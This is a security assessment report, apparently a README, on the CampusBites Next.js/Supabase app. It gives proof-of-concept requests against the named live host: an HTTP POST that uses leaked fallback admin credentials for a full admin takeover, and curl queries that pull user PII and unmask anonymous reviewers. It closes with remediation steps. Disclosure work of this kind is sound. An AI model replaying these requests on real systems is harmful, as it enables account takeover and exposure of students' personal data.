# 🛡️ Security Assessment & Vulnerability Report: CampusBites

An end-to-end black-box penetration testing and security assessment report for **CampusBites** (`campusbites-liard.vercel.app`), a Next.js (App Router) + Supabase application.

> **Disclaimer:** This assessment was conducted exclusively for educational and authorized testing purposes. All testing adhered to ethical hacking standards, and no malicious actions or destructive data modifications were executed.

---

## 📌 Executive Summary

During a black-box security audit, multiple vulnerabilities were identified across the application stack—ranging from **PostgREST RLS misconfigurations** to **source code leakage** in public Git history. 

The most critical finding allowed an unauthenticated attacker to extract hardcoded fallback credentials from historical Git commits and successfully authenticate via a Next.js Server Action (`adminLoginAction`), resulting in a **Full Administrative Account Takeover**.

---

## 📊 Summary of Findings

| ID | Title | Severity | Status |
|---|---|---|---|
| **CB-01** | Hardcoded Fallback Credentials via Git History Mining | 🔴 **CRITICAL (9.8)** | **Verified / Exploited** |
| **CB-02** | Supabase Row-Level Security (RLS) Misconfiguration (PII Leak) | 🟠 **HIGH (7.5)** | **Verified** |
| **CB-03** | Anonymity Flag Bypass via Foreign-Key Relation Joining | 🟡 **MEDIUM (5.3)** | **Verified** |

---

## 🔍 Detailed Findings & Proof of Concepts (PoC)

### 🔴 CB-01: Full Admin Panel Takeover via Hardcoded Fallback Credentials

* **Vulnerability Class:** Hardcoded Credentials / Improper Authentication (CWE-798 / CWE-287)
* **CVSS v3.1 Score:** **9.8** (`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`)

#### 1. Analysis
Reconnaissance of client-side JavaScript bundles (`2havfo3crrxe8.js`) revealed that `/admin-login` utilizes a Next.js Server Action (`adminLoginAction` with ID `600f604a95c2b754d12f0b2f26e41539057fdc61ec`).

Public OSINT & Git commit history mining (`git log --all`) uncovered historical fallback authentication logic in `app/actions.ts`:

```typescript
const expectedId = process.env.ADMIN_PANEL_ID || "bossadmin";
const expectedPassword = process.env.ADMIN_PANEL_PASSWORD || "openthegate";

```

#### 2. Proof of Concept (PoC)

Invoking the Server Action directly with the discovered fallback credentials:

```http
POST /admin-login HTTP/1.1
Host: campusbites-liard.vercel.app
Next-Action: 600f604a95c2b754d12f0b2f26e41539057fdc61ec
Content-Type: text/plain;charset=UTF-8

["bossadmin","openthegate"]

```

#### 3. Result

The server responded with **HTTP 200 OK** and issued an authenticated HMAC session cookie (`admin_panel_session`), granting full access to administrative sub-routes (`/admin/users`, `/admin/dishes`, `/admin/reports`, `/admin/settings`).

---

### 🟠 CB-02: Unauthenticated PII Data Leakage via Supabase RLS

* **Vulnerability Class:** Improper Access Control / Missing Row-Level Security (CWE-284)
* **CVSS v3.1 Score:** **7.5** (`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N`)

#### 1. Analysis

Extraction of the client bundle (`39b_ie2w8r49z.js`) revealed the public Supabase REST endpoint and `anon` key. Due to missing `SELECT` Row-Level Security (RLS) policies on the backend database, unauthenticated users could query restricted tables directly.

#### 2. Proof of Concept (PoC)

```bash
curl -s "[https://yfmjnxedpuqxfwcyzyfx.supabase.co/rest/v1/users?select=](https://yfmjnxedpuqxfwcyzyfx.supabase.co/rest/v1/users?select=)*" \
  -H "apikey: <ANON_KEY>" \
  -H "Authorization: Bearer <ANON_KEY>"

```

#### 3. Result

Returned full user profiles including names, Google OAuth email addresses, internal roles, and avatar URLs.

---

### 🟡 CB-03: Review Anonymity Bypass via Relation Joining

* **Vulnerability Class:** Information Exposure / Privacy Violation (CWE-200)
* **CVSS v3.1 Score:** **5.3** (`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N`)

#### 1. Analysis

Although the UI supports setting `is_anonymous: true` on student reviews, PostgREST foreign-key joins allow unauthenticated clients to append the `users` table relation to any anonymous review.

#### 2. Proof of Concept (PoC)

```bash
curl -s "[https://yfmjnxedpuqxfwcyzyfx.supabase.co/rest/v1/reviews?select=id,review_text,is_anonymous,users(id,full_name,email)&is_anonymous=eq.true](https://yfmjnxedpuqxfwcyzyfx.supabase.co/rest/v1/reviews?select=id,review_text,is_anonymous,users(id,full_name,email)&is_anonymous=eq.true)" \
  -H "apikey: <ANON_KEY>" \
  -H "Authorization: Bearer <ANON_KEY>"

```

#### 3. Result

Successfully revealed the reviewer's real identity and email address alongside their "anonymous" feedback.

---

## 🛠️ Verification Note on Write Operations

Initial assumptions suggested Row-Level Security permitted `PATCH` (update) operations due to receiving `HTTP 204 No Content` responses. Further testing confirmed this was a PostgREST false positive (silent 0-row modification no-op when `Prefer: return=minimal` is used).

**Write-access verification confirmed RLS correctly blocks unauthorized `INSERT`, `UPDATE`, and `DELETE` requests.**

---

## 💡 Key Remediation Steps

1. **Production Environment Variables:** Set explicit, strong values for `ADMIN_PANEL_ID` and `ADMIN_PANEL_PASSWORD` in Vercel to override fallbacks.
2. **Fail-Closed Logic:** Remove default credential strings (`|| "bossadmin"`) from codebase files.
3. **Database RLS Hardening:** Enable strict `SELECT` Row-Level Security policies on the `users` and `reviews` tables in Supabase.
4. **Git History Scrubbing:** Purge historical commits containing sensitive default values using `git-filter-repo`.

```

```
